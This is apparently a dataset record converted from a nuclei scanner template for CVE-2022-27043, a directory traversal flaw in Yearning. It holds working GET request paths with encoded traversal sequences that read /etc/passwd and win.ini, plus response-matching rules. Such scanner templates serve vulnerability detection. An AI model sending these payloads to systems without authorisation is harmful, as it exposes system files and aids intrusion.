# Slot: 4d0fd033bbe0cf9d
## Domain
security/nuclei/high

## Invariant
Yearning - Directory Traversal

## Context
tags: cve, cve2022, yearning, lfi, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2022/CVE-2022-27043.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/front//%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c/etc/passwd', '{{BaseURL}}/front//%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c/windows/win.ini']

## Gate
- dsl part=body values=["regex('root:.*:0:0:', body) || contains_all(body, '[fonts]', 'for 16-bit app support')", "contains(content_type, 'text/plain')", 'status_code == 200'] cond=and

## Embedding
6+4A/gzu/f8G+Q/uGQQNDPURBAoF/hLq7goO8vnWAQQA/QcN+//z/hYN6gD67/gF+v38DPYO/QUWCwP2DgDXCw/4+eHvGAv+6hETAwbx+/f/Cfr4+Pr8EBQI+ecMB+wIDPz8f/QT+fQDBvv8//wJ+Rbh/Pn/AwID9/gg8wEDCBUHFAcL9QcEDATyAvz79wDx9hTxAvz6AwrqBfYBDP/rEgby9h755vkM/QUB/fUA+P7tDfEH7/X+CgT++f///vH7AvkCAQIL9/wWBvkK9/8H7Ar5+AgW/Ony9QQUB+rv86IC7AMD6vsC/ggNEff5BPkX+fYSBuzv7fsXMA8A8hEREuQF+gMREv/0BfzvAvQD/B8EAQf9Bv/x+vj8+QMFCPUDBAQFF/r+BPb/+Q3fD/71Cv76/f8UC/cVDQb7/OIUEq4HEw3tCQjt8wMIDP38/w0hBvn29gJHAvj79wD5/fECEv4HFAETA/P8EQIIBPIRB/oFBA75AQsL9er1AA0CGAPu

## Metadata
- source: marked
- severity: high
